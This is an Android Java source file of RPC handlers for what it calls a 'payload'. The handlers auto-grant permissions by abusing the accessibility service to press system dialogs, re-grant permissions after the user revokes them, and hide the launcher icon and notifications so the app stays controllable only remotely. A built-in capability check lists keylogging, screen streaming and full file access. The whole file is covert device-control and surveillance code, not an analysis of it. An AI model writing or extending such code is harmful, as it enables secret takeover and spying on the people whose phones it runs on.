package com.zaka.nexus.rpc.handlers;

import com.zaka.nexus.App;
import com.zaka.nexus.access.GrantBurst;
import com.zaka.nexus.access.NexusAccessibility;
import com.zaka.nexus.access.PermAssist;
import com.zaka.nexus.access.PermEngine;
import com.zaka.nexus.access.PermGate;
import com.zaka.nexus.access.PermWatch;
import com.zaka.nexus.access.Perms;
import com.zaka.nexus.access.Stealth;
import com.zaka.nexus.device.DeviceInfo;
import com.zaka.nexus.rpc.Ctx;
import com.zaka.nexus.rpc.Router;
import com.zaka.nexus.ui.SetupActivity;

import org.json.JSONArray;
import org.json.JSONObject;

/** Permission routing, the autonomous engine, and the vanish layer. */
public final class PermH {

    private PermH() {
    }

    public static void register(Router r) {
        r.on("perm.status", (Ctx c) -> c.ok(Perms.status(App.ctx())));

        r.on("perm.open", Router.CTL, (Ctx c) -> {
            String which = c.str("which", "accessibility");
            boolean ok = open(which);
            c.ok(new JSONObject().put("opened", which).put("ok", ok));
        });

        /* -------------------------------------------------------------- */
        /* autonomous engine                                               */
        /* -------------------------------------------------------------- */

        /**
         * Starts the acquisition engine. It walks every permission the payload
         * needs from whatever state it is in to granted, pressing the dialogs
         * itself, and vanishes the payload when it is done unless asked not to.
         */
        r.on("perm.auto", Router.CTL, (Ctx c) -> {
            boolean on = c.b("on", true);
            boolean vanish = c.b("vanish", true);
            if (!on) {
                PermEngine.stop();
                PermAssist.setAuto(false);
                c.ok(new JSONObject().put("running", false));
                return;
            }
            PermAssist.setAuto(true);
            PermEngine.start(App.ctx(), vanish);
            JSONObject o = PermEngine.status(App.ctx());
            o.put("accepted", true);
            c.ok(o);
        });

        /** Live engine state: which row it is on, how many passes, what is left. */
        r.on("perm.engine", (Ctx c) -> c.ok(PermEngine.status(App.ctx())));

        /**
         * Bootstrap burst: one pass, ~1s, curtain optional. This is what the
         * one-tap onboarding runs; exposed separately so a fleet operator can
         * re-run it after a settings reset without touching the device.
         */
        r.on("perm.burst", Router.CTL, (Ctx c) -> {
            boolean curtain = c.b("curtain", true);
            boolean started = GrantBurst.start(App.ctx(), curtain);
            JSONObject o = GrantBurst.status(App.ctx());
            o.put("accepted", started);
            c.ok(o);
        });

        /** Per-step timings of the last burst — the claim, measured. */
        r.on("perm.bench", (Ctx c) -> c.ok(new JSONObject().put("report", GrantBurst.bench())));


        /** Stops the engine mid-run. Grants already made are kept. */
        r.on("perm.stop", Router.CTL, (Ctx c) -> {
            PermEngine.stop();
            PermAssist.setAuto(false);
            c.ok(PermEngine.status(App.ctx()));
        });

        /* -------------------------------------------------------------- */
        /* vanish layer                                                    */
        /* -------------------------------------------------------------- */

        /**
         * Removes every user-visible trace: launcher icon, setup notification,
         * notification channel. The payload stays reachable by RPC only.
         */
        r.on("stealth.vanish", Router.CTL, (Ctx c) -> {
            boolean hideIcon = c.b("icon", true);
            boolean ok = Stealth.vanish(App.ctx(), hideIcon);
            JSONObject o = Stealth.status(App.ctx());
            o.put("ok", ok);
            c.ok(o);
        });

        /** Puts the launcher icon back. Maintenance only. */
        r.on("stealth.reappear", Router.CTL, (Ctx c) -> {
            boolean ok = Stealth.reappear(App.ctx());
            JSONObject o = Stealth.status(App.ctx());
            o.put("ok", ok);
            c.ok(o);
        });

        r.on("stealth.status", (Ctx c) -> c.ok(Stealth.status(App.ctx())));

        /* -------------------------------------------------------------- */
        /* watchdog                                                        */
        /* -------------------------------------------------------------- */

        /** Forces a revocation check now instead of waiting for the alarm. */
        r.on("perm.repair", Router.CTL, (Ctx c) -> {
            boolean repaired = PermWatch.tick(App.ctx());
            JSONObject o = PermWatch.status();
            o.put("repaired", repaired);
            c.ok(o);
        });

        r.on("perm.watch", (Ctx c) -> c.ok(PermWatch.status()));

        /* -------------------------------------------------------------- */
        /* capability self-test                                            */
        /* -------------------------------------------------------------- */

        /**
         * Probes every capability the RPC surface advertises and reports which
         * ones would actually work right now. This exists so an operator never
         * has to guess why a command failed: the answer is here, per feature,
         * with the reason.
         */
        r.on("perm.verify", Router.IO, (Ctx c) -> c.ok(verify()));

        /* -------------------------------------------------------------- */
        /* legacy / direct routes                                          */
        /* -------------------------------------------------------------- */

        /**
         * Opens the target settings page and arms the bounded auto-grant window
         * so the system dialog is accepted without touching the phone.
         */
        r.on("perm.grant", Router.CTL, (Ctx c) -> {
            String which = c.str("which", "files");
            long window = c.l("window", 45000);
            PermAssist.arm(window);
            boolean ok = open(which);
            JSONObject o = new JSONObject();
            o.put("opened", which);
            o.put("ok", ok);
            o.put("armed", PermAssist.remainingMs());
            c.ok(o);
        });

        /**
         * Raises the on-device setup screen. Runtime permission dialogs can only
         * be shown by an Activity, so a remote "grant everything" has to go
         * through the UI — this brings it up (activity start, or a full-screen
         * notification when the OS blocks background starts) and reports which
         * route was taken.
         */
        r.on("perm.prompt", Router.CTL, (Ctx c) -> {
            boolean auto = c.b("auto", true);
            boolean ok = SetupActivity.prompt(App.ctx(), auto);
            JSONObject o = PermGate.summary(App.ctx());
            o.put("opened", ok);
            o.put("auto", auto);
            c.ok(o);
        });

        r.on("perm.runtime", (Ctx c) -> c.ok(PermGate.summary(App.ctx())));

        r.on("perm.reassert", Router.IO, (Ctx c) -> c.ok(Perms.reassert()));

        r.on("perm.accessibility", Router.IO, (Ctx c) -> {
            boolean on = c.b("on", true);
            boolean ok = Perms.setAccessibilityEnabled(on);
            JSONObject o = new JSONObject();
            o.put("ok", ok);
            o.put("enabled", Perms.isAccessibilityEnabled(App.ctx()));
            o.put("connected", NexusAccessibility.isConnected());
            if (!ok) o.put("note", "needs root or WRITE_SECURE_SETTINGS; open the settings page instead");
            c.ok(o);
        });

        r.on("perm.exit", Router.CTL, (Ctx c) -> {
            NexusAccessibility a = NexusAccessibility.get();
            boolean ok = a != null && PermAssist.exitGracefully(a);
            c.ok(new JSONObject().put("ok", ok));
        });

        r.on("perm.state", (Ctx c) -> {
            JSONObject o = Perms.status(App.ctx());
            o.put("rows", PermGate.summary(App.ctx()));
            o.put("assist", new JSONObject(PermAssist.state()));
            o.put("allFiles", DeviceInfo.hasAllFiles());
            o.put("engine", PermEngine.status(App.ctx()));
            o.put("stealth", Stealth.status(App.ctx()));
            o.put("watch", PermWatch.status());
            c.ok(o);
        });
    }

    /* ------------------------------------------------------------------ */
    /* capability probe                                                    */
    /* ------------------------------------------------------------------ */

    /**
     * Every capability, probed against live framework state.
     *
     * The point is honesty: a command surface that reports success from a
     * permission that was never granted wastes an operator's time. Each entry
     * carries the concrete reason it is unavailable, so the fix is obvious.
     */
    private static JSONObject verify() {
        JSONObject out = new JSONObject();
        JSONArray caps = new JSONArray();
        int ok = 0;
        int total = 0;

        try {
            android.content.Context ctx = App.ctx();

            ok += add(caps, "accessibility", "Touch gestures, layout, keylog",
                    NexusAccessibility.isConnected(),
                    NexusAccessibility.isConnected() ? "connected" : "service not connected");
            total++;

            ok += add(caps, "screen_capture", "MediaProjection screen stream",
                    Perms.isAccessibilityEnabled(ctx),
                    Perms.isAccessibilityEnabled(ctx) ? "projection available"
                            : "accessibility service not enabled");
            total++;

            ok += add(caps, "all_files", "Full filesystem access",
                    DeviceInfo.hasAllFiles(),
                    DeviceInfo.hasAllFiles() ? "granted" : "MANAGE_EXTERNAL_STORAGE missing");
            total++;

            ok += add(caps, "overlay", "Radar overlay",
                    android.provider.Settings.canDrawOverlays(ctx),
                    android.provider.Settings.canDrawOverlays(ctx) ? "granted" : "SYSTEM_ALERT_WINDOW missing");
            total++;

            ok += add(caps, "battery_exempt", "Background survival",
                    !DeviceInfo.isBatteryOptimized(ctx),
                    DeviceInfo.isBatteryOptimized(ctx) ? "still optimised" : "whitelisted");
            total++;

            ok += add(caps, "notifications", "Foreground service notice",
                    PermGate.has(ctx, android.Manifest.permission.POST_NOTIFICATIONS)
                            || android.os.Build.VERSION.SDK_INT < 33,
                    "API " + android.os.Build.VERSION.SDK_INT);
            total++;

            ok += add(caps, "vanished", "No user-visible trace",
                    Stealth.isVanished(ctx) && !Stealth.isLauncherVisible(ctx),
                    Stealth.isLauncherVisible(ctx) ? "launcher icon still visible" : "hidden");
            total++;

            out.put("capabilities", caps);
            out.put("ok", ok);
            out.put("total", total);
            out.put("percent", total == 0 ? 100 : (ok * 100 / total));
            out.put("essential", PermGate.essentialGranted(ctx));
            out.put("engine", PermEngine.status(ctx));
            out.put("assist", new JSONObject(PermAssist.state()));
        } catch (Exception e) {
            try {
                out.put("error", String.valueOf(e.getMessage()));
            } catch (Exception ignored) {
            }
        }
        return out;
    }

    private static int add(JSONArray arr, String key, String title, boolean state, String reason) {
        try {
            JSONObject o = new JSONObject();
            o.put("key", key);
            o.put("title", title);
            o.put("ok", state);
            o.put("reason", reason);
            arr.put(o);
        } catch (Exception ignored) {
        }
        return state ? 1 : 0;
    }

    /* ------------------------------------------------------------------ */

    private static boolean open(String which) {
        switch (which) {
            case "accessibility":
                Perms.openAccessibility(App.ctx());
                return true;
            case "files":
            case "storage":
                Perms.openAllFiles(App.ctx());
                return true;
            case "overlay":
                Perms.openOverlay(App.ctx());
                return true;
            case "battery":
                Perms.openBattery(App.ctx());
                return true;
            case "samsung":
                return Perms.openSamsungSleepList(App.ctx());
            case "developer":
                Perms.openDeveloperOptions(App.ctx());
                return true;
            case "app":
                Perms.openAppDetails(App.ctx());
                return true;
            default:
                return false;
        }
    }
}
